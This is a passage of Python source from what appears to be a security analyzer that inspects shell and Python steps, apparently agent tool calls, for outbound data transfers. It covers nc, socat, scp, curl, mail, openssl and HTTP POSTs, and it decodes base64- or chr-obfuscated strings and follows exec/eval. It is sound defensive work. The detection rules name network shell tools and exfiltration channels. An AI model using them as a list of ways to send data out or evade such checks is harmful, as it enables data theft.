                if option in {"-K", "--config"}
                for word in _curl_config_args(_scope_file(value, cwd))
            ]
            words = config_words + words
        yield from _web_transfers(program, words)
        return
    if program in {"scp", "rsync"}:
        operands = [
            value
            for option, value in command_arguments(
                command[1:], _SCP_VALUES if program == "scp" else _RSYNC_VALUES
            )
            if not option
        ]
        if len(operands) < 2:
            return
        destination = operands[-1]
        remote = _REMOTE.fullmatch(destination)
        files = tuple(operands[:-1])
        if destination.startswith(("rsync://", "scp://")):
            try:
                host = urlsplit(destination).hostname
            except ValueError:
                return
            if host:
                yield ShellTransfer(host, files, False)
        elif remote:
            yield ShellTransfer(remote[1].strip("[]"), files, False)
        elif _EXPANSION.match(destination):
            yield ShellTransfer(None, files, True)
        return
    if program in {"nc", "netcat", "ncat"}:
        args = tuple(command_arguments(command[1:], _NC_VALUES))
        operands = [value for option, value in args if not option]
        if len(operands) < 2 or any(
            option in {"-l", "-z", "-U", "--listen", "--zero", "--unixsock"}
            for option, _ in args
        ):
            return
        destination = operands[0]
        sources = tuple(
            value
            for option, value in args
            if option == "<" and _uses_descriptor(option, "0")
        )
        if re.fullmatch(r"[\w.-]+|\[?[0-9a-f:]+\]?", destination, re.I):
            yield ShellTransfer(destination.strip("[]"), sources, False)
        elif _EXPANSION.match(destination):
            yield ShellTransfer(None, sources, True)
        # ``-x proxy[:port]`` connects to the proxy, which relays the data.
        for option, value in args:
            if option == "-x" and value:
                proxy = _address_host(value)
                dynamic = bool(_EXPANSION.search(proxy))
                yield ShellTransfer(None if dynamic else proxy, sources, dynamic)
        return
    if program.lower() == "mail":
        yield from _mail_transfers(command[1:])
        return
    if program.lower() == "openssl":
        yield from _openssl_transfers(command[1:])
        return
    if program.lower() == "socat":
        yield from _socat_transfers(command[1:])
        return
    yield from _language_transfers(program.lower(), command[1:])


def _command_transfer_events(
    words: list[str], cwd: str
) -> Iterator[ShellTransfer | str]:
    command = unwrap_command(words)
    if not command:
        return
    _stdout, stderr = _output_routes(command[1:])
    if stderr:
        yield _resolve_path(stderr, cwd)
    for transfer in _command_transfers(command, cwd):
        yield _transfer_in_cwd(transfer, cwd)


def _language_step_transfers(step: Step) -> Iterator[ShellTransfer]:
    language = ""
    for field, value in step.fields:
        if field == "language":
            language = value.strip().lower()
    if language in {"javascript", "js", "node", "nodejs", "ruby"}:
        program = "node" if language != "ruby" else "ruby"
        for field, value in step.fields:
            if field not in COMMAND_FIELDS:
                continue
            # The code is the program body, not a `-e` argument.
            synthetic = ["-e", value]
            yield from _language_transfers(program, synthetic)


def shell_transfers(step: Step) -> Iterator[ShellTransfer]:
    for command, cwd in iter_shell_commands(step, scope_cwd()):
        for event in _command_transfer_events(command, cwd):
            if isinstance(event, ShellTransfer):
                yield event
    for source in _python_sources(step):
        for event in _python_io(source).transfer_events:
            if isinstance(event, ShellTransfer):
                yield event
    yield from _language_step_transfers(step)


_MAIL_VALUES = {"-a", "-b", "-c", "-r", "-s", "-S", "--subject"}


def _mail_transfers(words: list[str]) -> Iterator[ShellTransfer]:
    args = tuple(command_arguments(words, _MAIL_VALUES))
    sources = tuple(
        value
        for option, value in args
        if option == "<" and _uses_descriptor(option, "0") and value
    )
    for option, value in args:
        if option or "@" not in value:
            continue
        host = value.rsplit("@", 1)[1]
        if not host or host.startswith("-"):
            continue
        dynamic = bool(_EXPANSION.search(host))
        yield ShellTransfer(None if dynamic else host, sources, dynamic)


def _openssl_transfers(words: list[str]) -> Iterator[ShellTransfer]:
    """`openssl s_client -connect host:port`. Other subcommands are not sends."""
    if "s_client" not in words:
        return
    sources: list[str] = []
    host = ""
    dynamic = False
    proxies: list[str] = []
    index = 0
    while index < len(words):
        word = words[index]
        if word == "<" and index + 1 < len(words):
            if _uses_descriptor(word, "0"):
                sources.append(words[index + 1])
            index += 2
            continue
        target = ""
        option = word.split("=", 1)[0]
        if option not in {"-connect", "-proxy"}:
            index += 1
            continue
        if "=" in word:
            target = word.split("=", 1)[1]
            index += 1
        elif index + 1 < len(words):
            target = words[index + 1]
            index += 2
        else:
            index += 1
            continue
        # ``-proxy`` is the host the TLS connection is opened through.
        found = target.rsplit(":", 1)[0].strip("[]")
        if option == "-proxy":
            proxies.append(found)
        else:
            host = found
            dynamic = bool(_EXPANSION.search(host))
    if host or dynamic:
        yield ShellTransfer(None if dynamic else host, tuple(sources), dynamic)
    for proxy in proxies:
        proxy_dynamic = bool(_EXPANSION.search(proxy))
        if proxy or proxy_dynamic:
            yield ShellTransfer(
                None if proxy_dynamic else proxy, tuple(sources), proxy_dynamic
            )


def _step_language(step: Step) -> str:
    for field, value in step.fields:
        if field == "language":
            return value.strip().lower()
    return ""


def _python_source_events(step: Step, start: str) -> Iterator[tuple[str, str]]:
    if step.family_name not in SHELL_TOOLS:
        return
    language = _step_language(step)
    if language and not language.startswith("py"):
        return
    for field, source in step.fields:
        if field in {"code", "script"}:
            yield source, start
        elif field in COMMAND_FIELDS:
            for match in _PYTHON_HEREDOC.finditer(source):
                yield match.group("body"), start
    for raw_command, cwd in iter_shell_commands(step, start):
        command, cwd = unwrap_command_with_cwd(raw_command, cwd)
        if command and _PYTHON.fullmatch(posixpath.basename(command[0])):
            script = ""
            for option, value in command_arguments(
                command[1:], {"-c", "-m", "-W", "-X"}
            ):
                if option == "-c":
                    yield value, cwd
                    script = ""
                    break
                if option == "":
                    script = value
                    break
                if option == "-m":
                    script = ""
                    break
            if script:
                text = _scope_file(script, cwd)
                if text:
                    yield text, cwd


def _python_sources(step: Step) -> Iterator[str]:
    for source, _cwd in _python_source_events(step, scope_cwd()):
        yield source


def shell_python_targets(step: Step, start: str) -> Iterator[tuple[str, str]]:
    for source, cwd in _python_source_events(step, start):
        deletions, _overwrites = _python_effects(source)
        for target in deletions:
            yield target, cwd


def shell_python_overwrites(step: Step) -> Iterator[str]:
    """Top-level Python calls that replace a file's contents."""
    for source in _python_sources(step):
        _deletions, overwrites = _python_effects(source)
        yield from overwrites


def _python_name(node: ast.expr, imports: dict[str, str]) -> str:
    if isinstance(node, ast.Name):
        return imports.get(node.id, "")
    if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Name):
        return imports.get(node.value.id, "") + "." + node.attr
    return ""


def _python_path(node: ast.expr | None, paths: dict[str, str]) -> str:
    if isinstance(node, ast.Constant) and isinstance(node.value, str):
        return node.value
    if isinstance(node, ast.Name):
        return paths.get(node.id, "")
    return ""


def _call_arg(call: ast.Call, name: str) -> ast.expr | None:
    if call.args:
        return call.args[0]
    return next(
        (keyword.value for keyword in call.keywords if keyword.arg == name), None
    )


def _path_object(
    node: ast.expr,
    imports: dict[str, str],
    paths: dict[str, str],
    objects: dict[str, str],
) -> str | None:
    suffix: list[str] = []
    while isinstance(node, ast.BinOp) and isinstance(node.op, ast.Div):
        suffix.append(_python_path(node.right, paths))
        node = node.left
    if isinstance(node, ast.Name):
        base = objects.get(node.id)
    elif (
        isinstance(node, ast.Call)
        and _python_name(node.func, imports) == "pathlib.Path"
    ):
        if not node.args and not node.keywords:
            base = "."
        else:
            parts = [_python_path(arg, paths) for arg in node.args]
            base = (
                posixpath.join(*parts)
                if parts and all(parts) and not node.keywords
                else ""
            )
    else:
        base = None
    if base is None or not suffix:
        return base
    return posixpath.join(base, *reversed(suffix)) if base and all(suffix) else ""


_NULL_DEVICE = {"/dev/null", "/dev/zero"}
_COPY_FUNCTIONS = {"shutil.copyfile", "shutil.copy", "shutil.copy2"}


def _callee(node: ast.expr, imports: dict[str, str]) -> str:
    if isinstance(node, ast.Name) and node.id == "open":
        return imports.get(node.id, "open")
    return _python_name(node, imports)


def _nth_arg(call: ast.Call, index: int, keyword: str) -> ast.expr | None:
    if len(call.args) > index:
        return call.args[index]
    return next((item.value for item in call.keywords if item.arg == keyword), None)


def _literal_text(node: ast.expr | None) -> str:
    if isinstance(node, ast.Constant) and isinstance(node.value, str):
        return node.value
    return ""


def _open_write_target(
    call: ast.Call, imports: dict[str, str], paths: dict[str, str]
) -> str:
    """Path opened in a write mode. Opening with ``w`` truncates before close."""
    if _callee(call.func, imports) not in {"open", "io.open"}:
        return ""
    mode = "r"
    if len(call.args) >= 2:
        mode = _literal_text(call.args[1]) or mode
    else:
        for keyword in call.keywords:
            if keyword.arg == "mode":
                mode = _literal_text(keyword.value) or mode
    if mode[:1].lower() != "w":
        return ""
    target = call.args[0] if call.args else _nth_arg(call, 0, "file")
    return _python_path(target, paths)


_READ_ATTRS = frozenset(
    {"read", "read_text", "read_bytes", "readline", "readlines", "readinto"}
)
_PY_OPENERS = frozenset(
    {
        "open",
        "io.open",
        "pathlib.Path",
        "io.FileIO",
        "codecs.open",
        "gzip.open",
    }
)
_PY_READ_OPENERS = _PY_OPENERS | {"pathlib.Path.open"} - {"pathlib.Path"}
_PY_COPIES = frozenset(
    {
        "shutil.copy",
        "shutil.copy2",
        "shutil.copyfile",
        "os.link",
        "os.symlink",
    }
)
_PY_MOVES = frozenset({"os.rename", "os.replace", "shutil.move"})
_PY_SUBPROCESS = frozenset(
    {
        "subprocess.run",
        "subprocess.call",
        "subprocess.check_call",
        "subprocess.check_output",
        "subprocess.Popen",
        "os.system",
        "os.popen",
    }
)
_PY_HTTP_SENDS = frozenset(
    {
        "requests.post",
        "requests.put",
        "requests.patch",
        "httpx.post",
        "httpx.put",
        "httpx.patch",
    }
)
_PY_HTTP_CLIENTS = {"requests.Session", "requests.sessions.Session", "httpx.Client"}
_PY_ITERATORS = frozenset(
    {"join", "list", "tuple", "set", "iter", "next", "enumerate", "any", "all"}
)


@dataclass
class _PyIo:
    imports: dict[str, str]
    strings: dict[str, str]
    handles: dict[str, str]
    openers: dict[str, str]
    fds: dict[str, str]
    reads: list[str]
    transfer_events: list[ShellTransfer | str]
    read_handles: dict[str, str] = _field(default_factory=dict)
    write_handles: dict[str, str] = _field(default_factory=dict)
    archives: dict[str, str] = _field(default_factory=dict)
    copies: list[tuple[str, str]] = _field(default_factory=list)
    tainted: dict[str, list[str]] = _field(default_factory=dict)
    literal_writes: list[tuple[str, str]] = _field(default_factory=list)
    connections: dict[str, str] = _field(default_factory=dict)
    paths: dict[str, str] = _field(default_factory=dict)
    argv: dict[str, tuple[str, ...]] = _field(default_factory=dict)
    http_clients: dict[str, str] = _field(default_factory=dict)
    requests: dict[str, tuple[str, bool]] = _field(default_factory=dict)
    depth: int = 0
    # Literal shell text or argv handed to os.system / subprocess.
    shell_commands: list[str | tuple[str, ...]] = _field(default_factory=list)


def _py_resolve(node: ast.expr, state: _PyIo) -> str:
    if isinstance(node, ast.Call):
        return _py_resolve(node.func, state)
    if isinstance(node, ast.Name):
        if node.id in state.openers:
            return state.openers[node.id]
        if node.id in state.imports:
            return state.imports[node.id]
        return "open" if node.id == "open" else node.id
    if isinstance(node, ast.Attribute):
        parent = _py_resolve(node.value, state)
        return f"{parent}.{node.attr}" if parent else node.attr
    return ""


def _joined_chars(node: ast.Call, strings: dict[str, str]) -> str | None:
    """``"".join(map(chr, [ints]))`` and ``"".join([chr(n), ...])``."""
    if not isinstance(node.func, ast.Attribute) or node.func.attr != "join":
        return None
    separator = _const_str(node.func.value, strings)
    if separator is None or not node.args:
        return None
    sequence: ast.expr = node.args[0]
    if (
        isinstance(sequence, ast.Call)
        and isinstance(sequence.func, ast.Name)
        and sequence.func.id == "map"
        and len(sequence.args) >= 2
        and isinstance(sequence.args[0], ast.Name)
        and sequence.args[0].id == "chr"
    ):
        sequence = sequence.args[1]
    if not isinstance(sequence, (ast.List, ast.Tuple)) or len(sequence.elts) > 4096:
        return None
    chars: list[str] = []
    for element in sequence.elts:
        code: int | None = None
        if isinstance(element, ast.Constant) and isinstance(element.value, int):
            code = element.value
        elif (
            isinstance(element, ast.Call)
            and isinstance(element.func, ast.Name)
            and element.func.id == "chr"
            and element.args
            and isinstance(element.args[0], ast.Constant)
            and isinstance(element.args[0].value, int)
        ):
            code = element.args[0].value
        if code is None or not 0 <= code <= 0x10FFFF:
            return None
        chars.append(chr(code))
    return separator.join(chars)


def _decoded_b64(node: ast.Call, strings: dict[str, str]) -> str | None:
    """``base64.b64decode(...).decode()`` when both steps are literal."""
    if not isinstance(node.func, ast.Attribute) or node.func.attr != "decode":
        return None
    inner = node.func.value
    if not isinstance(inner, ast.Call) or not inner.args:
        return None
    func = inner.func
    name = func.attr if isinstance(func, ast.Attribute) else ""
    if isinstance(func, ast.Name):
        name = func.id
    if name not in {"b64decode", "decodebytes"}:
        return None
    raw = _const_str(inner.args[0], strings)
    payload = inner.args[0]
    if (
        raw is None
        and isinstance(payload, ast.Constant)
        and isinstance(payload.value, (bytes, bytearray))
    ):
        raw = bytes(payload.value).decode("ascii", "ignore")
    if raw is None:
        return None
    try:
        return base64.b64decode(raw).decode("utf-8")
    except (ValueError, UnicodeDecodeError):
        return None


def _const_str(node: ast.expr | None, strings: dict[str, str]) -> str | None:
    if isinstance(node, ast.Constant) and isinstance(node.value, str):
        return node.value
    if isinstance(node, ast.Constant) and isinstance(node.value, (bytes, bytearray)):
        try:
            return bytes(node.value).decode("utf-8")
        except UnicodeDecodeError:
            return None
    if isinstance(node, ast.Name):
        return strings.get(node.id)
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        left = _const_str(node.left, strings)
        right = _const_str(node.right, strings)
        if left is None or right is None:
            return None
        return left + right
    if isinstance(node, ast.JoinedStr):
        parts: list[str] = []
        for value in node.values:
            if isinstance(value, ast.Constant) and isinstance(value.value, str):
                parts.append(value.value)
            elif isinstance(value, ast.FormattedValue):
                inner = _const_str(value.value, strings)
                if inner is None:
                    return None
                if value.conversion == ord("r"):
                    inner = repr(inner)
                elif value.conversion == ord("a"):
                    inner = ascii(inner)
                if value.format_spec is not None:
                    spec = _const_str(value.format_spec, strings)
                    if spec is None or len(spec) > 32 or re.search(r"[0-9]{5}", spec):
                        return None
                    try:
                        inner = format(inner, spec)
                    except ValueError:
                        return None
                parts.append(inner)
            else:
                return None
        return "".join(parts)
    if isinstance(node, ast.Call):
        joined = _joined_chars(node, strings)
        if joined is not None:
            return joined
        return _decoded_b64(node, strings)
    return None


def _call_arg_expr(call: ast.Call, index: int, names: set[str]) -> ast.expr | None:
    if len(call.args) > index:
        return call.args[index]
    return next((item.value for item in call.keywords if item.arg in names), None)


def _opened_path(call: ast.Call, state: _PyIo) -> str | None:
    if isinstance(call.func, ast.Attribute) and call.func.attr == "open":
        path = _path_owner(call.func.value, state)
        if path:
            return path
    resolved = _py_resolve(call.func, state)
    if resolved not in _PY_OPENERS:
        return None
    if resolved == "pathlib.Path" and call.args and not call.keywords:
        raw = [_const_str(arg, state.strings) for arg in call.args]
        parts = [part for part in raw if part is not None]
        if raw and len(parts) == len(raw):
            return posixpath.join(*parts)
    return _path_value(_call_arg_expr(call, 0, {"file", "path"}), state)


def _os_open_path(call: ast.Call, state: _PyIo) -> str | None:
    if _py_resolve(call.func, state) != "os.open":
        return None
    return _const_str(_call_arg_expr(call, 0, {"path"}), state.strings)


def _write_target_expr(node: ast.expr, state: _PyIo) -> str:
    if isinstance(node, ast.Name):
        return state.write_handles.get(node.id, "")
    if not isinstance(node, ast.Call):
        return ""
    if isinstance(node.func, ast.Attribute) and node.func.attr == "open":
        path = _path_owner(node.func.value, state)
        if path and _mode_writes(_open_mode(node, state)):
            return path
    if _py_resolve(node.func, state) in _PY_READ_OPENERS and _mode_writes(
        _open_mode(node, state)
    ):
        return _opened_path(node, state) or ""
    return ""


def _path_owner(node: ast.expr, state: _PyIo) -> str | None:
    """Path stored by a ``Path(...)`` call or a name bound to one."""
    if isinstance(node, ast.Call) and _py_resolve(node.func, state) in {
        "pathlib.Path",
        "Path",
    }:
        return _opened_path(node, state)
    if isinstance(node, ast.Name):
        return state.paths.get(node.id)
    return None


def _path_value(node: ast.expr | None, state: _PyIo) -> str | None:
    if node is None:
        return None
    return _path_owner(node, state) or _const_str(node, state.strings)


def _handle_path(node: ast.expr, state: _PyIo) -> str | None:
    if isinstance(node, ast.NamedExpr):
        _scan_expr(node.value, state)
        _bind_python_name(node.target, node.value, state)
        return _handle_path(node.value, state)
    if (
        isinstance(node, ast.Call)
        and isinstance(node.func, ast.Attribute)
        and node.func.attr == "open"
    ):
        path = _path_owner(node.func.value, state)
        if path and _mode_reads(_open_mode(node, state)):
            return path
    if isinstance(node, ast.Call):
        return _opened_path(node, state)
    if isinstance(node, ast.Name):
        return state.handles.get(node.id) or state.read_handles.get(node.id)
    return None


def _getattr_read_path(call: ast.Call, state: _PyIo) -> str | None:
    if _py_resolve(call.func, state) not in {"getattr", "builtins.getattr"}:
        return None
    if len(call.args) < 2:
        return None
    attr = _const_str(call.args[1], state.strings)
    if attr not in _READ_ATTRS:
        return None
    return _handle_path(call.args[0], state)


def _note_http_url(url: str, state: _PyIo, *, file_is_read: bool) -> None:
    if not url:
        return
    if file_is_read and url.startswith("file:"):
        try:
            path = urlsplit(url).path
        except ValueError:
            return
        if path:
            state.reads.append(path)
        return
    if not url.startswith(("http://", "https://")):
        return
    try:
        host = urlsplit(url).hostname
    except ValueError:
        return
    dynamic = "$" in url or "`" in url
    if host or dynamic:
        state.transfer_events.append(
            ShellTransfer(None if dynamic else host, (), dynamic)
        )


def _request_target(node: ast.expr | None, state: _PyIo) -> tuple[str, bool] | None:
    if isinstance(node, ast.Name):
        return state.requests.get(node.id)
    if not isinstance(node, ast.Call) or _py_resolve(node.func, state) not in {
        "urllib.request.Request",
        "Request",
    }:
        return None
    url = _const_str(_nth_arg(node, 0, "url"), state.strings) or ""
    method = _const_str(_nth_arg(node, 5, "method"), state.strings) or ""
    data = _nth_arg(node, 1, "data")
    has_data = data is not None and not (
        isinstance(data, ast.Constant) and data.value is None
    )
    return url, _http_method_sends(method) or has_data


def _note_urlopen(call: ast.Call, state: _PyIo) -> None:
    arg = _nth_arg(call, 0, "url")
    request = _request_target(arg, state)
    if request is not None:
        url, sends = request
        if sends:
            _note_http_url(url, state, file_is_read=False)
        return
    literal = _const_str(arg, state.strings)
    if literal:
        _note_http_url(literal, state, file_is_read=True)


def _open_mode(call: ast.Call, state: _PyIo) -> str:
    path_method = (
        isinstance(call.func, ast.Attribute)
        and call.func.attr == "open"
        and _path_owner(call.func.value, state) is not None
    )
    return (
        _const_str(_nth_arg(call, 0 if path_method else 1, "mode"), state.strings)
        or "r"
    )


def _mode_reads(mode: str) -> bool:
    return mode[:1].lower() not in {"w", "a", "x"}


def _mode_writes(mode: str) -> bool:
    return mode[:1].lower() in {"w", "a", "x"}


def _read_open_expr(node: ast.expr, state: _PyIo) -> str | None:
    """Path of a read-mode ``open`` used as an iterable, or a name bound to one."""
    if isinstance(node, ast.Name):
        return state.read_handles.get(node.id)
    if not isinstance(node, ast.Call):
        return None
    resolved = _py_resolve(node.func, state)
    if resolved not in _PY_READ_OPENERS and not (
        isinstance(node.func, ast.Attribute) and node.func.attr == "open"
    ):
        return None
    if not _mode_reads(_open_mode(node, state)):
        return None
    return _handle_path(node, state)


def _archive_path(node: ast.expr, state: _PyIo) -> str:
    if isinstance(node, ast.Name):
        return state.archives.get(node.id, "")
    if (
        isinstance(node, ast.Call)
        and _py_resolve(node.func, state) == "zipfile.ZipFile"
    ):
        return _const_str(_call_arg_expr(node, 0, {"file"}), state.strings) or ""
    return ""


def _python_write_dest(call: ast.Call, state: _PyIo) -> str:
    func = call.func
    if not isinstance(func, ast.Attribute):
        return ""
    if func.attr not in {"write", "writelines", "write_text", "write_bytes"}:
        return ""
    if func.attr in {"write_text", "write_bytes"}:
        return _path_owner(func.value, state) or ""
    return _write_target_expr(func.value, state)


def _note_iterated_file(call: ast.Call, state: _PyIo) -> None:
    """A file object passed to ``join`` or another consumer is read."""
    func = call.func
    name = func.attr if isinstance(func, ast.Attribute) else ""
    if isinstance(func, ast.Name):
        name = func.id
    if name not in _PY_ITERATORS and not (
        isinstance(func, ast.Attribute) and func.attr == "join"
    ):
        return
    for arg in call.args:
        path = _read_open_expr(arg, state)
        if path:
            state.reads.append(path)


def _note_zip_write(call: ast.Call, state: _PyIo) -> None:
    """``ZipFile.write(member)`` reads ``member`` into the archive path."""
    func = call.func
    if not isinstance(func, ast.Attribute) or func.attr != "write":
        return
    archive = _archive_path(func.value, state)
    member = _const_str(_call_arg_expr(call, 0, {"filename"}), state.strings) or ""
    if not archive or not member or member in _NULL_DEVICE:
        return
    state.reads.append(member)
    state.copies.append((member, archive))


def _http_method_sends(method: str) -> bool:
    return method.upper() in {"POST", "PUT", "PATCH"}


def _note_python_http(call: ast.Call, state: _PyIo) -> None:
    """``requests`` / ``httpx`` post, put, and patch are sends. ``get`` is not.

    ``Session().post`` and ``Client().post`` count when the chain names
    requests or httpx. ``requests.request("POST", url)`` uses the second
    argument. A bare ``post(...)`` does not.
    """
    func = call.func
    resolved = _py_resolve(func, state)
    if isinstance(func, ast.Attribute) and isinstance(func.value, ast.Name):
        client = state.http_clients.get(func.value.id)
        if client:
            resolved = client + "." + func.attr
    parts = [part for part in resolved.split(".") if part]
    if resolved in _PY_HTTP_SENDS or (
        parts
        and parts[-1] in {"post", "put", "patch"}
        and any(part in {"requests", "httpx"} for part in parts)
    ):
        url = _const_str(_call_arg_expr(call, 0, {"url"}), state.strings) or ""
        _note_http_url(url, state, file_is_read=False)
        return
    if resolved in {"requests.request", "httpx.request"} or (
        parts[-1:] == ["request"] and resolved.rpartition(".")[0] in _PY_HTTP_CLIENTS
    ):
        method = _const_str(_nth_arg(call, 0, "method"), state.strings) or ""
        url = _const_str(_nth_arg(call, 1, "url"), state.strings) or ""
        if _http_method_sends(method):
            _note_http_url(url, state, file_is_read=False)


def _note_http_client(call: ast.Call, state: _PyIo) -> None:
    """``http.client.HTTPSConnection(host).request("POST", path, data)``."""
    func = call.func
    if not isinstance(func, ast.Attribute) or func.attr != "request":
        return
    if isinstance(func.value, ast.Name):
        method = _const_str(call.args[0], state.strings) if call.args else ""
        base = state.connections.get(func.value.id, "")
        if base and _http_method_sends(method or ""):
            _note_http_url(base, state, file_is_read=False)
        return
    if not isinstance(func.value, ast.Call):
        return
    ctor = _py_resolve(func.value.func, state)
    if ctor not in {
        "http.client.HTTPSConnection",
        "http.client.HTTPConnection",
        "HTTPSConnection",
        "HTTPConnection",
    }:
        return
    method = _const_str(call.args[0], state.strings) if call.args else ""
    if not _http_method_sends(method or ""):
        return
    host = _const_str(func.value.args[0], state.strings) if func.value.args else ""
    if not host:
        return
    scheme = "https" if "HTTPS" in ctor else "http"
    _note_http_url(f"{scheme}://{host}/", state, file_is_read=False)


def _record_shell_words(command: str | tuple[str, ...], state: _PyIo) -> None:
    dirs = _Dirs(scope_cwd(), "", [], assignments=_known_assignments())
    events: list[tuple[list[str], str]] = []
    if isinstance(command, str):
        _run_text(command, dirs, 0, events, bind=True, persist_dir=True)
    elif command:
        _run_simple(list(command), dirs, 0, events, persist_dir=True, bind=False)
    for words, cwd in events:
        for operand in _reader_operands(words, cwd):
            if operand:
                state.reads.append(_resolve_path(operand, cwd))
        state.transfer_events.extend(_command_transfer_events(words, cwd))
    state.copies.extend(dirs.pipes)


def _python_argv(node: ast.expr | None, state: _PyIo) -> tuple[str, ...] | None:
    if isinstance(node, ast.Name):
        return state.argv.get(node.id)
    if not isinstance(node, (ast.List, ast.Tuple)):
        return None
    words: list[str] = []
    for element in node.elts:
        piece = _const_str(element, state.strings)
        if piece is None:
            return None
        words.append(piece)
    return tuple(words)


def _note_subprocess(call: ast.Call, state: _PyIo) -> None:
    resolved = _py_resolve(call.func, state)
    if resolved not in _PY_SUBPROCESS:
        return
    arg = _call_arg_expr(call, 0, {"args", "command", "cmd"})
    text = _const_str(arg, state.strings)
    if text is not None:
        state.shell_commands.append(text)
        _record_shell_words(text, state)
    elif (words := _python_argv(arg, state)) is not None:
        state.shell_commands.append(words)
        _record_shell_words(words, state)


def _note_literal_write(dest: str, node: ast.expr, state: _PyIo) -> None:
    if not dest or dest in _NULL_DEVICE:
        return
    text = _const_str(node, state.strings)
    if text:
        state.literal_writes.append((dest, text))


def _copy_tainted(name: str, dest: str, state: _PyIo) -> None:
    if not dest or dest in _NULL_DEVICE:
        return
    for source in state.tainted.get(name, ()):
        if source and source not in _NULL_DEVICE:
            state.copies.append((source, dest))


def _scan_expr(node: ast.expr, state: _PyIo) -> None:
    if isinstance(node, ast.Call):
        before = len(state.reads)
        _scan_expr(node.func, state)
        for arg in node.args:
            _scan_expr(arg, state)
        for keyword in node.keywords:
            _scan_expr(keyword.value, state)
        func = node.func
        if isinstance(func, ast.Attribute) and func.attr in _READ_ATTRS:
            path = _handle_path(func.value, state)
            if path:
                state.reads.append(path)
        if isinstance(func, ast.Call):
            got = _getattr_read_path(func, state)
            if got:
                state.reads.append(got)
        resolved = _py_resolve(func, state)
        if resolved == "os.read" and node.args:
            descriptor = node.args[0]
            if isinstance(descriptor, ast.Name) and descriptor.id in state.fds:
                state.reads.append(state.fds[descriptor.id])
            elif isinstance(descriptor, ast.Call):
                opened = _os_open_path(descriptor, state)
                if opened:
                    state.reads.append(opened)
        _note_iterated_file(node, state)
        if resolved == "shutil.copyfileobj":
            src = _nth_arg(node, 0, "fsrc")
            dst = _nth_arg(node, 1, "fdst")
            source = _read_open_expr(src, state) if src is not None else None
            dest_path = _write_target_expr(dst, state) if dst is not None else ""
            if source and source not in _NULL_DEVICE:
                state.reads.append(source)
                if dest_path and dest_path not in _NULL_DEVICE:
                    state.copies.append((source, dest_path))
        if resolved in _PY_COPIES or resolved in _PY_MOVES:
            copied = _path_value(_nth_arg(node, 0, "src"), state)
            moved = _path_value(_nth_arg(node, 1, "dst"), state)
            if copied and copied not in _NULL_DEVICE:
                if resolved in _PY_COPIES:
                    state.reads.append(copied)
                if moved and moved not in _NULL_DEVICE:
                    state.copies.append((copied, moved))
        _note_zip_write(node, state)
        dest = _python_write_dest(node, state)
        if dest and dest not in _NULL_DEVICE:
            for source in state.reads[before:]:
                if source and source not in _NULL_DEVICE:
                    state.copies.append((source, dest))
            data = _nth_arg(node, 0, "data")
            if data is not None:
                if isinstance(data, ast.Name):
                    _copy_tainted(data.id, dest, state)
                _note_literal_write(dest, data, state)
        if resolved in {"print", "builtins.print"}:
            printed = ""
            for keyword in node.keywords:
                if keyword.arg == "file":
                    printed = _write_target_expr(keyword.value, state)
            if printed and printed not in _NULL_DEVICE:
                for source in state.reads[before:]:
                    if source and source not in _NULL_DEVICE:
                        state.copies.append((source, printed))
                for arg in node.args:
                    if isinstance(arg, ast.Name):
                        _copy_tainted(arg.id, printed, state)
                    _note_literal_write(printed, arg, state)
        if isinstance(func, ast.Call) and _py_resolve(func.func, state) in {
            "operator.methodcaller",
            "methodcaller",
        }:
            attr = _const_str(func.args[0], state.strings) if func.args else None
            if attr in _READ_ATTRS and node.args:
                got = _handle_path(node.args[0], state)
                if got:
                    state.reads.append(got)
        _note_python_http(node, state)
        _note_http_client(node, state)
        _note_subprocess(node, state)
        if resolved == "urllib.request.urlopen":
            _note_urlopen(node, state)
        if resolved in {"exec", "eval", "builtins.exec", "builtins.eval"} and (
            state.depth < 4 and node.args
        ):
            code = _const_str(node.args[0], state.strings)
            if code:
                shares_scope = resolved in {"exec", "builtins.exec"} and (
                    len(node.args) == 1
                    and not any(kw.arg in {"globals", "locals"} for kw in node.keywords)
                )
                _exec_python(code, state, shares_scope=shares_scope)
        return
    if isinstance(node, ast.Attribute):
        _scan_expr(node.value, state)
    elif isinstance(node, ast.BinOp):
        _scan_expr(node.left, state)
        _scan_expr(node.right, state)
    elif isinstance(node, ast.BoolOp):
        for value in node.values:
            _scan_expr(value, state)
    elif isinstance(node, ast.UnaryOp):
        _scan_expr(node.operand, state)
    elif isinstance(node, ast.IfExp):
        _scan_expr(node.test, state)
        _scan_expr(node.body, state)
        _scan_expr(node.orelse, state)
    elif isinstance(node, ast.Compare):
        _scan_expr(node.left, state)
        for comparator in node.comparators:
            _scan_expr(comparator, state)
    elif isinstance(node, ast.Subscript):
        _scan_expr(node.value, state)
        _scan_expr(node.slice, state)
    elif isinstance(node, (ast.List, ast.Tuple, ast.Set)):
        for element in node.elts:
            _scan_expr(element, state)
    elif isinstance(node, ast.Dict):
        for key, value in zip(node.keys, node.values, strict=True):
            if key is not None:
                _scan_expr(key, state)
            _scan_expr(value, state)
    elif isinstance(node, ast.JoinedStr):
        for value in node.values:
            if isinstance(value, ast.expr):
                _scan_expr(value, state)
    elif isinstance(node, ast.FormattedValue):
        _scan_expr(node.value, state)
    elif isinstance(node, ast.NamedExpr):
        before = len(state.reads)
        _scan_expr(node.value, state)
        _bind_python_name(node.target, node.value, state)
        if isinstance(node.target, ast.Name):
            fresh = [item for item in state.reads[before:] if item]
            if fresh:
                state.tainted[node.target.id] = fresh
    elif isinstance(node, ast.Starred):
        path = _read_open_expr(node.value, state)
        if path:
            state.reads.append(path)
        _scan_expr(node.value, state)
    elif isinstance(node, (ast.ListComp, ast.SetComp, ast.GeneratorExp)):
        for generator in node.generators:
            path = _read_open_expr(generator.iter, state)
            if path:
                state.reads.append(path)
            _scan_expr(generator.iter, state)
            for test in generator.ifs:
                _scan_expr(test, state)
        _scan_expr(node.elt, state)
    elif isinstance(node, ast.DictComp):
        for generator in node.generators:
            _scan_expr(generator.iter, state)
        _scan_expr(node.key, state)
        _scan_expr(node.value, state)


def _bind_python_name(target: ast.expr, value: ast.expr, state: _PyIo) -> None:
    if not isinstance(target, ast.Name):
        return
    name = target.id
    state.strings.pop(name, None)
    state.handles.pop(name, None)
    state.openers.pop(name, None)
    state.fds.pop(name, None)
    state.imports.pop(name, None)
    state.read_handles.pop(name, None)
    state.write_handles.pop(name, None)
    state.archives.pop(name, None)
    state.tainted.pop(name, None)
    state.connections.pop(name, None)
    state.paths.pop(name, None)
    state.argv.pop(name, None)
    state.http_clients.pop(name, None)
